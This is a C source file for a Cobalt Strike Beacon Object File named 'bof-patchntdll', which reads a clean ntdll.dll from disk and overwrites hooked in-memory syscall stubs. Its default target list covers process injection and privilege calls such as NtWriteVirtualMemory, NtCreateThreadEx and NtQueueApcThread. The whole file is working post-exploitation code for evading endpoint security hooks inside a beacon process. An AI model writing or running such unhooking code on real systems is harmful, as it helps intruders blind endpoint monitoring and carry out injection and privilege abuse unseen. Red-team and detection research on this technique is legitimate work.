/*
 * bof-patchntdll [functions]
 *
 * Restore hooked ntdll syscall stubs from the clean copy on disk.
 *
 * Unlike bof-unhook, which restores whole executable sections, this walks the
 * export table of C:\Windows\System32\ntdll.dll, resolves each requested
 * function and rewrites only the first bytes of the in-memory stub when they
 * differ from the file image.  Only the calling process is modified.
 *
 * The argument is a comma-separated function list; omit it for the usual
 * syscall set.
 */
#include "beacon.h"
#include "bofdefs.h"
#include "helpers.h"
#include "pehelp.h"

#define PATCH_LEN 24

static const char *default_funcs =
    "NtCreateFile,NtOpenProcess,NtReadVirtualMemory,NtWriteVirtualMemory,"
    "NtAllocateVirtualMemory,NtProtectVirtualMemory,NtCreateThreadEx,"
    "NtQueueApcThread,NtMapViewOfSection,NtUnmapViewOfSection,"
    "NtQuerySystemInformation,NtQueryInformationProcess,"
    "NtSetInformationThread,NtCreateUserProcess,NtOpenProcessToken,"
    "NtAdjustPrivilegesToken,NtDuplicateObject,NtClose,NtDelayExecution,"
    "NtWaitForSingleObject";

static int next_name(const char **pp, char *out, int cap)
{
    const char *p = *pp;
    int n = 0;

    while (*p == ' ' || *p == ',' || *p == '\t') p++;
    if (!*p) return 0;
    while (*p && *p != ',' && *p != ' ' && *p != '\t' && n < cap - 1)
        out[n++] = *p++;
    out[n] = 0;
    *pp = p;
    return n > 0;
}

void go(char *args, int alen)
{
    datap parser;
    char *list = NULL;
    int llen = 0;
    char path[MAX_PATH];
    unsigned char *file = NULL;
    unsigned int fsize = 0;
    bof_pe pe;
    HMODULE mod;
    unsigned char *base;
    const char *p;
    char name[128];
    int patched = 0, clean = 0, missing = 0, failed = 0;

    BeaconDataParse(&parser, args, alen);
    list = BeaconDataExtract(&parser, &llen);
    if (!list || !list[0]) list = (char *)default_funcs;

    if (!KERNEL32$GetSystemDirectoryA(path, sizeof(path))) {
        bof_error_win32("GetSystemDirectory", KERNEL32$GetLastError(),
                        "cannot locate the system directory");
        return;
    }
    bof_strncat(path, "\\ntdll.dll", sizeof(path) - bof_strlen(path) - 1);

    if (bof_read_file(path, &file, &fsize) != 0) {
        bof_error_win32("read ntdll.dll", KERNEL32$GetLastError(),
                        "the clean DLL is not readable; check the path");
        bof_error_context("path", path);
        return;
    }
    if (bof_pe_init(&pe, file, fsize) != 0) {
        bof_error_text("parse ntdll.dll", "not a valid PE32+ image");
        KERNEL32$VirtualFree(file, 0, MEM_RELEASE);
        return;
    }

    mod = KERNEL32$GetModuleHandleA("ntdll.dll");
    if (!mod) {
        bof_error_win32("GetModuleHandle(ntdll.dll)", KERNEL32$GetLastError(),
                        "ntdll is not loaded in this process");
        KERNEL32$VirtualFree(file, 0, MEM_RELEASE);
        return;
    }
    base = (unsigned char *)mod;

    BeaconPrintf(CALLBACK_OUTPUT, "================ ntdll syscall stub repair ================\n");
    BeaconPrintf(CALLBACK_OUTPUT, "[*] image: %s\n", path);

    p = list;
    while (next_name(&p, name, sizeof(name))) {
        DWORD rva = 0;
        unsigned char cleanbytes[PATCH_LEN];
        int plen;
        unsigned char *target;
        DWORD old = 0;

        if (bof_pe_export_rva(&pe, name, &rva) != 0 ||
            bof_pe_export_bytes(&pe, name, cleanbytes, PATCH_LEN) != 0) {
            BeaconPrintf(CALLBACK_OUTPUT, "  %-32s missing from the clean image\n", name);
            missing++;
            continue;
        }
        plen = bof_pe_stub_len(cleanbytes, PATCH_LEN);
        if (plen > PATCH_LEN) plen = PATCH_LEN;
        target = base + rva;

        if (bof_memcmp(target, cleanbytes, plen) == 0) {
            clean++;
            continue;
        }

        if (!KERNEL32$VirtualProtect(target, plen + 16,
                                     PAGE_EXECUTE_READWRITE, &old)) {
            bof_error_win32("VirtualProtect", KERNEL32$GetLastError(),
                            "cannot make the stub writable");
            bof_error_context("function", name);
            failed++;
            continue;
        }
        bof_memcpy(target, cleanbytes, plen);
        KERNEL32$VirtualProtect(target, plen + 16, old, &old);
        KERNEL32$FlushInstructionCache(KERNEL32$GetCurrentProcess(), target,
                                       plen);

        BeaconPrintf(CALLBACK_OUTPUT, "  %-32s patched at %p\n", name, target);
        patched++;
    }

    BeaconPrintf(CALLBACK_OUTPUT,
                 "\n[*] %d patched, %d already clean, %d missing, %d failed\n",
                 patched, clean, missing, failed);
    if (patched)
        BeaconPrintf(CALLBACK_OUTPUT,
                     "[*] new threads will use the restored stubs; existing hooks are gone\n");

    KERNEL32$VirtualFree(file, 0, MEM_RELEASE);
}
